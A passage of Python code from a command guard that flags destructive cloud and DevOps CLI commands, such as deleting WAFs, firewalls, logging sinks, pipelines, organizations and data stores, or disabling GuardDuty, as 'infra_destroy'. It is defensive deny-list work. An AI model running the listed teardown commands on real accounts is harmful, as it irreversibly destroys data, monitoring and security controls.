            ["macie2", "disable-macie"],
            ["detective", "delete-graph"],
            ["accessanalyzer", "delete-analyzer"]):
        hits.append("infra_destroy")
    # Disabling the detector in place: update-detector with
    # --no-enable (or --enable=false) turns GuardDuty off
    # without deleting it, so it trips the same rule; the
    # --enable form and other updates stay allowed.
    if cmd == "aws" and not dry_run and sub[:2] == [
            "guardduty", "update-detector"] and any(
            a == "--no-enable"
            or a.startswith("--enable=false")
            or a.startswith("--enable=False")
            for a in sub):
        hits.append("infra_destroy")
    # Turning Inspector off org-wide in place:
    # update-organization-configuration with an
    # auto-enable value of false stops scanning for
    # new member accounts; the enabling form and
    # other updates stay allowed. (There is no
    # delete-organization-configuration command.)
    if cmd == "aws" and not dry_run and sub[:2] == [
            "inspector2",
            "update-organization-configuration"] and any(
            a.endswith("=false") or a.endswith("=False")
            for a in sub):
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:3] in (
            ["logging", "sinks", "delete"],
            ["logging", "buckets", "delete"],
            ["logging", "logs", "delete"],
            ["monitoring", "dashboards", "delete"],
            ["monitoring", "policies", "delete"],
            ["monitoring", "channels", "delete"]):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:4] in (
            ["monitor", "log-analytics", "workspace", "delete"],
            ["monitor", "app-insights", "component", "delete"])
            or sub[:3] in (
            ["monitor", "diagnostic-settings", "delete"],
            ["monitor", "action-group", "delete"])):
        hits.append("infra_destroy")
    # Security-control destruction: deleting the web ACL,
    # firewall, protection, or security policy itself, so the
    # traffic it was filtering reaches the workload unfiltered.
    # Read forms and scoped deletes stay allowed: list/get/show/
    # describe, one security group, one network ACL entry, one
    # rule inside a security policy.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["wafv2", "delete-web-acl"],
            ["waf", "delete-web-acl"],
            ["waf-regional", "delete-web-acl"],
            ["wafv2", "delete-ip-set"],
            ["wafv2", "delete-regex-pattern-set"],
            ["wafv2", "delete-rule-group"],
            ["wafv2", "disassociate-web-acl"],
            ["shield", "delete-subscription"],
            ["shield", "delete-protection"],
            ["shield", "delete-protection-group"],
            ["network-firewall", "delete-firewall"],
            ["network-firewall", "delete-firewall-policy"],
            ["fms", "delete-policy"],
            ["route53resolver", "delete-firewall-rule-group"],
            ["ec2", "delete-verified-access-group"],
            ["ec2",
             "delete-verified-access-trust-provider"],
            ["ec2", "delete-verified-access-endpoint"],
            ["ec2", "delete-network-acl"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and (
            sub[:3] in (["compute", "security-policies", "delete"],
                        ["compute", "firewall-policies", "delete"],
                        ["compute", "network-firewall-policies",
                         "delete"])
            or sub[:3] == ["network-security", "address-groups",
                           "delete"]):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:3] in (
            ["network", "waf-policy", "delete"],
            ["network", "firewall", "delete"],
            ["security", "workspace-setting", "delete"])
            or sub[:4] in (
            ["network", "application-gateway", "waf-policy",
             "delete"],
            ["network", "firewall", "policy", "delete"],
            ["network", "front-door", "waf-policy", "delete"])):
        hits.append("infra_destroy")
    if cmd == "doctl" and sub[:3] == ["compute", "firewall",
                                      "delete"]:
        hits.append("infra_destroy")
    if cmd == "hcloud" and sub[:2] == ["firewall", "delete"]:
        hits.append("infra_destroy")
    if cmd == "linode-cli" and sub[:2] == ["firewalls", "delete"]:
        hits.append("infra_destroy")
    if cmd == "vultr-cli" and sub[:3] == ["firewall", "group",
                                          "delete"]:
        hits.append("infra_destroy")
    # CI/CD control-plane destruction: deleting the pipeline,
    # build project, workflow, or GitOps app itself, or disabling
    # the workflow, so code ships with no checks left running.
    # Read forms and scoped deletes stay allowed: list/get/show/
    # view, one workflow run, one secret, one workflow run of an
    # Argo workflow.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["codebuild", "delete-project"],
            ["codebuild", "delete-report-group"],
            ["codebuild", "delete-webhook"],
            ["codepipeline", "delete-pipeline"],
            ["codepipeline", "delete-webhook"],
            ["codedeploy", "delete-application"],
            ["codedeploy", "delete-deployment-group"],
            ["codecommit", "delete-repository"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:3] in (
            ["builds", "triggers", "delete"],
            ["deploy", "delivery-pipelines", "delete"],
            ["deploy", "targets", "delete"],
            ["source", "repos", "delete"]):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:2] in (["pipelines", "delete"],
                                    ["repos", "delete"])
                        or sub[:3] == ["devops", "project",
                                       "delete"]):
        hits.append("infra_destroy")
    if cmd == "gh" and sub[:2] == ["workflow", "disable"]:
        hits.append("infra_destroy")
    if cmd == "glab" and sub[:2] == ["repo", "delete"]:
        hits.append("infra_destroy")
    if cmd == "jenkins-cli" and sub[:1] == ["delete-job"]:
        hits.append("infra_destroy")
    # Nagios XI on-server host-delete script
    # removes the host config permanently; the
    # service variant is scoped and stays allowed.
    if cmd.startswith("php") and any(
            a.rsplit("/", 1)[-1]
            == "nagiosql_delete_host.php" for a in args):
        hits.append("infra_destroy")
    # Chef/Puppet/SaltStack config-management
    # teardown is CLI-first. Bulk and estate
    # forms gate: knife cookbook/node bulk
    # delete (regex-matched), cookbook delete
    # --all/-a (every version), environment
    # delete (estate-wide config, prior
    # environment-delete precedent), and
    # chef-server-ctl cleanse (stops services,
    # deletes server data/logs/config). Puppet
    # node purge revokes the cert and removes
    # the node from PuppetDB/console;
    # puppetserver ca clean removes the agent
    # certificate. Salt salt-key -D/--delete-all
    # deletes every minion key and forces fleet
    # re-auth, and a glob delete matches many
    # minions at once. Single named knife
    # node/client/role/data-bag/cookbook
    # deletes, one exact salt-key delete or
    # reject, list/show/upload, ca list/sign,
    # and agent runs stay allowed.
    if cmd == "knife" and (
            sub[:3] in (["cookbook", "bulk", "delete"],
                        ["node", "bulk", "delete"])
            or sub[:2] == ["environment", "delete"]
            or (sub[:2] == ["cookbook", "delete"]
                and any(a == "--all"
                        or re.fullmatch(r"-[a-z]*a[a-z]*", a)
                        for a in sub[2:]))):
        hits.append("infra_destroy")
    if cmd == "chef-server-ctl" and sub[:1] == ["cleanse"]:
        hits.append("infra_destroy")
    if (cmd == "puppet" and sub[:2] == ["node", "purge"]) \
            or (cmd == "puppetserver"
                and sub[:2] == ["ca", "clean"]):
        hits.append("infra_destroy")
    if cmd == "salt-key":
        delete_all = any(
            a == "--delete-all"
            or (re.fullmatch(r"-[A-Za-z]*D[A-Za-z]*", a)
                and not a.startswith("-d"))
            for a in args)
        glob_delete = False
        for i, a in enumerate(args):
            value = None
            if a in ("-d", "--delete") and i + 1 < len(args):
                value = args[i + 1]
            elif a.startswith("--delete="):
                value = a.split("=", 1)[1]
            elif a.startswith("-d") and len(a) > 2:
                value = a[2:]
            if value and any(ch in value for ch in "*?["):
                glob_delete = True
        if delete_all or glob_delete:
            hits.append("infra_destroy")
    # Bitrise CLI escape hatch: bitrise api with a
    # DELETE method on /apps/<slug> (path relative to
    # https://api.bitrise.io/v0.1) deletes the app.
    # Reads and scoped subpath deletes stay allowed.
    if cmd == "bitrise" and sub[:1] == ["api"]:
        method_delete = any(
            a.upper() in ("-XDELETE", "--request=DELETE")
            or (a in ("-X", "--request")
                and i + 1 < len(args)
                and args[i + 1].upper() == "DELETE")
            for i, a in enumerate(args))
        app_path = any(
            re.fullmatch(r"/apps/[^/]+", a) for a in args)
        if method_delete and app_path:
            hits.append("infra_destroy")
    # Semaphore project deletion is irreversible
    # (pipelines, jobs, and artifacts lost) and
    # CLI-only: sem delete project <name>. Scoped
    # sem deletes and reads stay allowed.
    if cmd == "sem" and sub[:2] == ["delete", "project"]:
        hits.append("infra_destroy")
    # Concourse teardown is CLI-only: fly
    # destroy-pipeline (alias dp) removes the
    # pipeline with all collected data incl.
    # build history and resource versions, and
    # fly destroy-team (alias dt) removes the
    # team with all its pipelines. The binary
    # name is shared with Fly.io, whose CLI has
    # no destroy-pipeline/dp/destroy-team/dt
    # subcommands, and -t/--target is the
    # Concourse global target flag. Pause,
    # archive (logs retained), set-pipeline,
    # delete-target (local CLI config), and
    # reads stay allowed.
    if cmd == "fly" and sub[:1] in (
            ["destroy-pipeline"], ["dp"],
            ["destroy-team"], ["dt"]):
        hits.append("infra_destroy")
    # Argo CD app delete cascades by default: the app
    # plus every managed resource. The record-only
    # --cascade=false form (last flag wins) stays
    # allowed; proj delete always gates. Flux delete
    # helmrelease uninstalls the release the way helm
    # uninstall does, and source deletes gate for
    # every source kind, not only git. Suspend,
    # resume, reconcile, and get stay allowed.
    if cmd == "argocd" and sub[:2] == ["proj", "delete"]:
        hits.append("infra_destroy")
    if cmd == "argocd" and sub[:2] == ["app", "delete"]:
        cascade = True
        rest = sub[2:]
        for a in rest:
            # pflag bool flags take no separate value, so
            # only the =false form is record-only; a bare
            # --cascade (or a stray false positional) is
            # still a cascading delete.
            if a == "--cascade":
                cascade = True
            elif a.startswith("--cascade="):
                cascade = a.split("=", 1)[1] not in ("false", "0")
        if cascade:
            hits.append("infra_destroy")
    # Spinnaker spin pipeline delete (alias del)
    # permanently removes the pipeline definition;
    # -a/--application and -n/--name ride after the
    # subcommand, global --gate-endpoint/--config
    # before it. List, get, save, update, and
    # execute stay allowed.
    if cmd == "spin" and sub[:2] in (
            ["pipeline", "delete"], ["pipeline", "del"]):
        hits.append("infra_destroy")
    # Octopus Deploy project delete is permanent:
    # new CLI octopus project delete and legacy
    # octo delete-project. Release/package deletes
    # and the reversible octo disable-project stay
    # allowed.
    if (cmd == "octopus" and sub[:2] == ["project", "delete"]) \
            or (cmd == "octo"
                and sub[:1] == ["delete-project"]):
        hits.append("infra_destroy")
    # Axiom dataset delete permanently removes
    # the dataset and all its data. Routine
    # retention trim and list stay allowed.
    if cmd == "axiom" and sub[:2] == ["dataset", "delete"]:
        hits.append("infra_destroy")
    # Tekton tkn pipeline/task delete removes the
    # definition estate the way spin pipeline delete
    # does; -n/--namespace is a persistent flag and
    # can ride before the subcommand. Run-history
    # deletes (pipelinerun/taskrun, incl. --all) and
    # list/describe/start stay allowed.
    if cmd == "tkn" and sub[:2] in (
            ["pipeline", "delete"], ["task", "delete"]):
        hits.append("infra_destroy")
    # Argo Workflows cron/template delete removes
    # the schedule and definition estate the way
    # tkn pipeline/task delete does, and bulk
    # argo delete --all/-A wipes every run in the
    # namespace (or all namespaces); -n/--namespace
    # is a persistent flag and can ride before the
    # subcommand. Named single-run deletes,
    # suspend/resume, list/get/submit, and
    # --dry-run forms stay allowed.
    if cmd == "argo" and not dry_run and (
            sub[:2] in (["cron", "delete"],
                        ["template", "delete"])
            or (sub[:1] == ["delete"]
                and ("--all" in sub or "-A" in sub))):
        hits.append("infra_destroy")
    # Flagsmith project/environment/organisation
    # delete removes the flag estate; --api-url is a
    # global flag and can ride before the subcommand
    # on self-hosted instances. Feature/segment
    # deletes, environment key delete, flag override
    # deletes, and list/get stay allowed.
    if cmd == "flagsmith" and sub[:2] in (
            ["project", "delete"], ["environment", "delete"],
            ["env", "delete"], ["organisation", "delete"],
            ["org", "delete"]):
        hits.append("infra_destroy")
    # AWX CLI (awxkit) organization, inventory,
    # project, and credential delete is the same
    # estate teardown as the API form; --conf.*
    # global flags can ride before the resource.
    # Template, host, group, team, user, schedule,
    # and token deletes, list/get, and launch
    # forms stay allowed.
    if cmd == "awx" and sub[:2] in (
            ["organizations", "delete"],
            ["inventories", "delete"],
            ["projects", "delete"],
            ["credentials", "delete"]):
        hits.append("infra_destroy")
    # Rundeck rd projects delete removes the
    # project with all its jobs and node sources,
    # and rd jobs purge deletes every job matching
    # the query; --url/--authtoken global flags
    # can ride before the subcommand. Execution
    # history wipes, key delete, list, and run
    # forms stay allowed.
    if cmd == "rd" and sub[:2] in (
            ["projects", "delete"], ["jobs", "purge"]):
        hits.append("infra_destroy")
    # OpenTaco taco unit rm/delete/remove deletes
    # the unit, the state estate for its tracked
    # infrastructure. Unlock, lock, restore,
    # download, and list forms stay allowed.
    if cmd == "taco" and sub[:2] in (
            ["unit", "rm"], ["unit", "delete"],
            ["unit", "remove"]):
        hits.append("infra_destroy")
    # env0 environment destroy deletes real
    # infrastructure and requires confirmation;
    # the legacy bare env0 destroy form from
    # @env0/cli v1 does the same. Archive leaves
    # resources untouched and stays allowed, as
    # do deploy, list, and project forms.
    if cmd == "env0" and (sub[:2] == [
            "environment", "destroy"]
            or sub[:1] == ["destroy"]):
        hits.append("infra_destroy")
    # Scalr CLI delete-workspace removes the state
    # estate and delete-environment cascades its
    # workspaces. Reads and run forms stay allowed.
    if cmd == "scalr" and sub[:1] in (
            ["delete-workspace"], ["delete-environment"]):
        hits.append("infra_destroy")
    # UptimeRobot CLI monitor delete is the same
    # irreversible teardown as the API form.
    # List/get/pause/start stay allowed.
    if cmd == "uptimerobot" and sub[:2] == [
            "monitors", "delete"]:
        hits.append("infra_destroy")
    if cmd == "flux" and (sub[:1] == ["uninstall"]
                          or sub[:2] in (["delete", "kustomization"],
                                         ["delete", "helmrelease"])
                          or sub[:3] in (["delete", "source", "git"],
                                         ["delete", "source", "helm"],
                                         ["delete", "source", "oci"],
                                         ["delete", "source",
                                          "bucket"])):
        hits.append("infra_destroy")
    # Org/account/billing destruction: deleting or leaving the
    # organization, closing the account, cancelling the
    # subscription, or unlinking billing, so every resource and
    # guardrail under it goes with it. Read forms and billing
    # link stay allowed: list/describe/show/get.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["organizations", "delete-organization"],
            ["organizations", "leave-organization"],
            ["organizations", "remove-account-from-organization"],
            ["organizations", "delete-organizational-unit"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and (sub[:2] == ["organizations", "delete"]
                            or sub[:3] in (
                                ["billing", "projects", "unlink"],
                                ["resource-manager", "folders",
                                 "delete"],
                                ["resource-manager", "liens",
                                 "delete"])):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:3] in (
            ["account", "management-group", "delete"],
            ["account", "subscription", "cancel"])
            or sub[:4] == ["billing", "invoice", "section",
                           "delete"]):
        hits.append("infra_destroy")
    # Messaging and event namespace destruction: the broker,
    # namespace, domain, queue, or trigger itself through the
    # provider CLI, with in-flight messages and every consumer
    # under it gone and no undo on the far side. Read forms
    # stay allowed: list/describe/show/get, plus dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["mq", "delete-broker"],
            ["scheduler", "delete-schedule-group"],
            ["scheduler", "delete-schedule"],
            ["pipes", "delete-pipe"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:3] in (
            ["tasks", "queues", "delete"],
            ["scheduler", "jobs", "delete"],
            ["eventarc", "triggers", "delete"]):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:3] in (
            ["servicebus", "namespace", "delete"],
            ["servicebus", "queue", "delete"],
            ["servicebus", "topic", "delete"],
            ["eventhubs", "namespace", "delete"],
            ["eventhubs", "eventhub", "delete"],
            ["eventgrid", "domain", "delete"],
            ["eventgrid", "topic", "delete"],
            ["relay", "namespace", "delete"],
            ["notification-hub", "namespace", "delete"])
            or sub[:2] in (["signalr", "delete"],
                           ["webpubsub", "delete"])):
        hits.append("infra_destroy")
    # Edge and API-management destruction: the load-balancer
    # routing config, API gateway, CDN/front-door profile, or
    # accelerator itself through the provider CLI, so public
    # traffic stops reaching every backend behind it with no
    # undo on the far side. Read forms stay allowed:
    # list/describe/show/get, plus dry runs and one scoped
    # address or API inside a surviving gateway.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["globalaccelerator", "delete-accelerator"],
            ["globalaccelerator",
             "delete-custom-routing-accelerator"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:3] in (
            ["compute", "url-maps", "delete"],
            ["compute", "backend-services", "delete"],
            ["compute", "backend-buckets", "delete"],
            ["compute", "target-https-proxies", "delete"],
            ["compute", "target-http-proxies", "delete"],
            ["compute", "global-forwarding-rules", "delete"],
            ["api-gateway", "gateways", "delete"],
            ["api-gateway", "apis", "delete"],
            ["api-gateway", "api-configs", "delete"],
            ["endpoints", "services", "delete"],
            ["apigee", "environments", "delete"]):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:3] in (
            ["cdn", "profile", "delete"],
            ["cdn", "endpoint", "delete"],
            ["network", "front-door", "delete"],
            ["afd", "profile", "delete"],
            ["afd", "endpoint", "delete"])
            or sub[:4] == ["network", "traffic-manager",
                           "profile", "delete"]):
        hits.append("infra_destroy")
    # az apim delete takes the whole API Management
    # service; az apim deletedservice purge permanently
    # purges a soft-deleted service inside its recovery
    # window, so the restore path goes with it. Scoped
    # api/operation/product deletes and reads stay allowed.
    if cmd == "az" and (sub[:2] in (["apim", "delete"],)
                        or sub[:3] == ["apim",
                                       "deletedservice",
                                       "purge"]):
        hits.append("infra_destroy")
    # IBM API Connect: apic products:delete removes a
    # retired or deprecated product from its catalog and
    # apic products:clear --confirm clears every product
    # and API from the catalog. Reads, clones, and the
    # local config:delete stay allowed.
    if cmd == "apic" and sub[:1] in (["products:delete"],
                                    ["products:clear"]):
        hits.append("infra_destroy")
    # IoT, media, and integration destruction: the thing, rule,
    # portal, channel, flow, ETL job, transfer server, fleet,
    # batch queue, or state machine itself through the provider
    # CLI, with every device, stream, or scheduled run under it
    # gone and no undo on the far side. Read forms and scoped
    # deletes stay allowed: list/describe/show/get, one device
    # certificate, one Glue table or trigger, one DataSync
    # location, one Transfer user, one media input, dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["iot", "delete-thing"],
            ["iot", "delete-thing-group"],
            ["iot", "delete-thing-type"],
            ["iot", "delete-topic-rule"],
            ["iot", "delete-policy"],
            ["iotsitewise", "delete-portal"],
            ["iotevents", "delete-detector-model"],
            ["iotanalytics", "delete-pipeline"],
            ["greengrassv2", "delete-core-device"],
            ["mediaconvert", "delete-queue"],
            ["medialive", "delete-channel"],
            ["mediaconnect", "delete-flow"],
            ["mediapackage", "delete-channel"],
            ["mediastore", "delete-container"],
            ["ivs", "delete-channel"],
            ["kinesisvideo", "delete-stream"],
            ["appflow", "delete-flow"],
            ["glue", "delete-job"],
            ["glue", "delete-workflow"],
            ["datasync", "delete-task"],
            ["transfer", "delete-server"],
            ["gamelift", "delete-fleet"],
            ["batch", "delete-compute-environment"],
            ["batch", "delete-job-queue"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:3] in (
            ["data-fusion", "instances", "delete"],):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:3] in (
            ["iot", "hub", "delete"],
            ["iot", "dps", "delete"],
            ["logic", "workflow", "delete"],
            ["logic", "integration-account", "delete"])
            or sub[:4] == ["iot", "central", "app", "delete"]):
        hits.append("infra_destroy")
    # Comms and workplace destruction: the contact center,
    # engagement app, email configuration set, meeting account,
    # app service, workflow domain, mail organization, web
    # portal, voice domain, assistant, dialog agent, comms or
    # maps account, hosting plan, static site, or Spring app
    # itself through the provider CLI, with every flow, queue,
    # identity, or deployment under it gone and no undo on the
    # far side. Read forms and scoped deletes stay allowed:
    # list/show/get, one contact flow or email identity in a
    # surviving instance, one terminated workspace, dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["connect", "delete-instance"],
            ["pinpoint", "delete-app"],
            ["ses", "delete-configuration-set"],
            ["chime", "delete-account"],
            ["apprunner", "delete-service"],
            ["swf", "deprecate-domain"],
            ["workmail", "delete-organization"],
            ["workspaces-web", "delete-portal"],
            ["voice-id", "delete-domain"],
            ["wisdom", "delete-assistant"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:4] in (
            ["dialogflow", "cx", "agents", "delete"],):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:2] in (
            ["communication", "delete"],
            ["staticwebapp", "delete"],
            ["spring", "delete"]) or sub[:3] in (
            ["maps", "account", "delete"],
            ["appservice", "plan", "delete"])):
        hits.append("infra_destroy")
    # Observability and data-plane remnants: the app monitor,
    # Grafana workspace, cross-account sink, monitored
    # application, resilience app, data pipeline, or data
    # domain itself, and the Azure Grafana workspace or data
    # collection rule/endpoint feeding it. Deleting the monitor
    # stops collection and deleting the container takes its
    # definition and history with no undo on the far side.
    # Read forms and scoped deletes stay allowed: list/show/get,
    # one canary, one trace group (members survive), one chaos
    # experiment template, dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["rum", "delete-app-monitor"],
            ["grafana", "delete-workspace"],
            ["oam", "delete-sink"],
            ["application-insights", "delete-application"],
            ["resiliencehub", "delete-app"],
            ["datapipeline", "delete-pipeline"],
            ["datazone", "delete-domain"]):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:2] in (
            ["grafana", "delete"],) or sub[:4] in (
            ["monitor", "data-collection", "rule", "delete"],
            ["monitor", "data-collection", "endpoint",
             "delete"])):
        hits.append("infra_destroy")
    # Specialty data-store remnants: the FHIR, imaging, genomics,
    # supply-chain, finance, search, knowledge, data-exchange,
    # or clean-room store itself, the Spanner database, AlloyDB
    # cluster, Memorystore instance, or healthcare dataset, and
    # the Azure SQL database or Recovery Services vault. These
    # hold the records, not a copy of them, and deleting the
    # store takes its contents with no undo on the far side.
    # Read forms and scoped deletes stay allowed: list/describe,
    # one data source in a surviving index, dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["healthlake", "delete-fhir-datastore"],
            ["medical-imaging", "delete-datastore"],
            ["omics", "delete-reference-store"],
            ["omics", "delete-sequence-store"],
            ["supplychain", "delete-instance"],
            ["finspace", "delete-environment"],
            ["cloudsearch", "delete-domain"],
            ["opensearchserverless", "delete-collection"],
            ["kendra", "delete-index"],
            ["qbusiness", "delete-application"],
            ["dataexchange", "delete-data-set"],
            ["cleanrooms", "delete-collaboration"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:3] in (
            ["spanner", "databases", "delete"],
            ["alloydb", "clusters", "delete"],
            ["memorystore", "instances", "delete"],
            ["healthcare", "datasets", "delete"]):
        hits.append("infra_destroy")
    if cmd == "az" and sub[:3] in (
            ["sql", "db", "delete"],
            ["recoveryservices", "vault", "delete"]):
        hits.append("infra_destroy")
    # Governance and control-plane remnants: the AppConfig
    # application, Verified Access instance, VPC Lattice service
    # network, global network, Control Tower landing zone,
    # Service Catalog portfolio, Proton environment, CodeStar
    # project, Audit Manager assessment, RAM resource share,
    # license configuration, or IAM Identity Center instance
    # itself. Deleting the container tears down the governance
    # or sharing structure other accounts and teams hang off,
    # with no undo on the far side. Read forms and scoped
    # deletes stay allowed: list forms, one configuration
    # profile in a surviving application, dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["appconfig", "delete-application"],
            ["ec2",
             "delete-verified-access-instance"],
            ["vpc-lattice", "delete-service-network"],
            ["networkmanager", "delete-global-network"],
            ["controltower", "delete-landing-zone"],
            ["servicecatalog", "delete-portfolio"],
            ["proton", "delete-environment"],
            ["codestar", "delete-project"],
            ["auditmanager", "delete-assessment"],
            ["ram", "delete-resource-share"],
            ["license-manager",
             "delete-license-configuration"],
            ["sso-admin", "delete-instance"]):
        hits.append("infra_destroy")
    # Dev-tools, Lookout, and ML remnants: the CodeGuru
    # repository association or profiling group, Lookout
    # anomaly detector, equipment dataset or model, vision
    # project, Fraud Detector detector or model, Inspector
    # assessment target, Personalize solution, Forecast
    # predictor, Rekognition project, or Comprehend endpoint
    # itself. Deleting the container drops the trained model,
    # detector history, or review coverage with no undo on
    # the far side. Scoped forms stay allowed: one alert in
    # a surviving detector, one model version in a surviving
    # vision project, read forms, dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["codeguru-reviewer",
             "disassociate-repository"],
            ["codeguruprofiler", "delete-profiling-group"],
            ["lookoutmetrics", "delete-anomaly-detector"],
            ["lookoutequipment", "delete-dataset"],
            ["lookoutequipment", "delete-model"],
            ["lookoutvision", "delete-project"],
            ["frauddetector", "delete-detector"],
            ["frauddetector", "delete-model"],
            ["inspector", "delete-assessment-target"],
            ["personalize", "delete-solution"],
            ["forecast", "delete-predictor"],
            ["rekognition", "delete-project"],
            ["comprehend", "delete-endpoint"]):
        hits.append("infra_destroy")
    # Language and document AI remnants: the Translate
    # terminology or parallel-data corpus, Transcribe
    # vocabulary, vocabulary filter, or custom language
    # model, Polly lexicon, Textract adapter, Comprehend
    # entity recognizer or flywheel, or Bedrock flow itself.
    # Deleting the container drops the trained model or
    # curated language asset other jobs depend on, with no
    # undo on the far side. Scoped forms stay allowed: one
    # FAQ in a surviving Kendra index, one Lex bot alias,
    # one adapter version, one transcription job, read
    # forms, dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["translate", "delete-terminology"],
            ["translate", "delete-parallel-data"],
            ["transcribe", "delete-vocabulary"],
            ["transcribe", "delete-vocabulary-filter"],
            ["transcribe", "delete-language-model"],
            ["polly", "delete-lexicon"],
            ["textract", "delete-adapter"],
            ["comprehend", "delete-entity-recognizer"],
            ["comprehend", "delete-flywheel"],
            ["bedrock-agent", "delete-flow"]):
        hits.append("infra_destroy")
    # Media, location, and IoT remnants: the MediaTailor
    # playback configuration, channel, or source location,
    # Location Service map, tracker, geofence collection,
    # route calculator, or place index, IVS chat room, IoT
    # Events detector model or input, IoT TwinMaker
    # workspace, GameLift Streams stream group, or Ground
    # Station mission profile or dataflow endpoint group
    # itself. Deleting the container drops the configured
    # service other clients depend on, with no undo on the
    # far side. Scoped forms stay allowed: one geofence in
    # a surviving collection, one program in a surviving
    # MediaTailor channel, one chat message, read forms,
    # dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["mediatailor", "delete-playback-configuration"],
            ["mediatailor", "delete-channel"],
            ["mediatailor", "delete-source-location"],
            ["location", "delete-map"],
            ["location", "delete-tracker"],
            ["location", "delete-geofence-collection"],
            ["location", "delete-route-calculator"],
            ["location", "delete-place-index"],
            ["ivschat", "delete-room"],
            ["iotevents", "delete-detector-model"],
            ["iotevents", "delete-input"],
            ["iottwinmaker", "delete-workspace"],
            ["gameliftstreams", "delete-stream-group"],
            ["groundstation", "delete-mission-profile"],
            ["groundstation",
             "delete-dataflow-endpoint-group"]):
        hits.append("infra_destroy")
    # Workplace and contact remnants: the SES v2
    # configuration set, contact list (with every contact
    # on it), or dedicated IP pool, AppStream fleet, stack,
    # or image builder, Chime SDK Voice SIP media
    # application, voice profile domain (every enrolled
    # voice print), voice connector, or connector group,
    # Connect outbound campaign or its instance config,
    # Amazon Q App, WorkSpaces pool, or WorkSpaces IP
    # access control group itself. Deleting the container
    # drops the configured service other clients depend
    # on, with no undo on the far side. Scoped forms stay
    # allowed: one contact in a surviving list, one event
    # destination, one AppStream user or entitlement, one
    # phone number, one voice profile in a surviving
    # domain, read forms, dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["sesv2", "delete-configuration-set"],
            ["sesv2", "delete-contact-list"],
            ["sesv2", "delete-dedicated-ip-pool"],
            ["appstream", "delete-fleet"],
            ["appstream", "delete-stack"],
            ["appstream", "delete-image-builder"],
            ["chime-sdk-voice",
             "delete-sip-media-application"],
            ["chime-sdk-voice",
             "delete-voice-profile-domain"],
            ["chime-sdk-voice", "delete-voice-connector"],
            ["chime-sdk-voice",
             "delete-voice-connector-group"],
            ["connectcampaigns", "delete-campaign"],
            ["connectcampaigns",
             "delete-connect-instance-config"],
            ["qapps", "delete-q-app"],
            ["workspaces", "terminate-workspaces-pool"],
            ["workspaces", "delete-ip-group"]):
        hits.append("infra_destroy")
    # Chime, AppStream, and WorkSpaces remnants: the
    # Chime SDK messaging channel (with its message
    # history) or channel flow, Chime SDK identity app
    # instance (every user and endpoint under it), SIP
    # rule routing calls into a voice connector,
    # AppStream directory config, app block or its
    # builder, or fleet image, WorkSpaces bundle other
    # desktops launch from, or connection alias clients
    # resolve. Deleting the container drops the
    # configured service other clients depend on, with
    # no undo on the far side. Scoped forms stay allowed:
    # one app instance user, one entitlement in a
    # surviving stack, one email identity or template,
    # one meeting, read forms, dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["chime-sdk-messaging", "delete-channel"],
            ["chime-sdk-messaging", "delete-channel-flow"],
            ["chime-sdk-identity", "delete-app-instance"],
            ["chime-sdk-voice", "delete-sip-rule"],
            ["appstream", "delete-directory-config"],
            ["appstream", "delete-app-block-builder"],
            ["appstream", "delete-app-block"],
            ["appstream", "delete-image"],
            ["workspaces", "delete-workspace-bundle"],
            ["workspaces", "delete-connection-alias"]):
        hits.append("infra_destroy")
    # Messaging, GameLift, Deadline, and HealthOmics
    # remnants: the Pinpoint email or SMS/voice
    # configuration set other senders route through,
    # the WhatsApp business account itself, GameLift
    # build, script, alias, matchmaking configuration,
    # or game session queue, Deadline farm or queue,
    # and HealthOmics workflow or reference store.
    # Deleting the container drops the configured
    # service other clients depend on, with no undo on
    # the far side. Scoped forms stay allowed: one
    # Deadline job, one HealthOmics run, read forms,
    # dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["pinpoint-email", "delete-configuration-set"],
            ["pinpoint-sms-voice-v2",
             "delete-configuration-set"],
            ["pinpoint-sms-voice",
             "delete-configuration-set"],
            ["socialmessaging",
             "disassociate-whatsapp-business-account"],
            ["gamelift", "delete-build"],
            ["gamelift", "delete-script"],
            ["gamelift", "delete-alias"],
            ["gamelift", "delete-matchmaking-configuration"],
            ["gamelift", "delete-game-session-queue"],
            ["deadline", "delete-farm"],
            ["deadline", "delete-queue"],
            ["omics", "delete-workflow"]):
        hits.append("infra_destroy")
    # AppSync, IoT Analytics, IoT SiteWise, and
    # Personalize remnants: the GraphQL API clients
    # call, the IoT Analytics dataset, channel, or
    # datastore holding the ingested history, the
    # SiteWise asset or project modeling the plant,
    # and the Personalize campaign serving
    # recommendations. Deleting the container drops
    # the configured service other clients depend on,
    # with no undo on the far side. Scoped forms stay
    # allowed: one AppSync API key, read forms, dry
    # runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["appsync", "delete-graphql-api"],
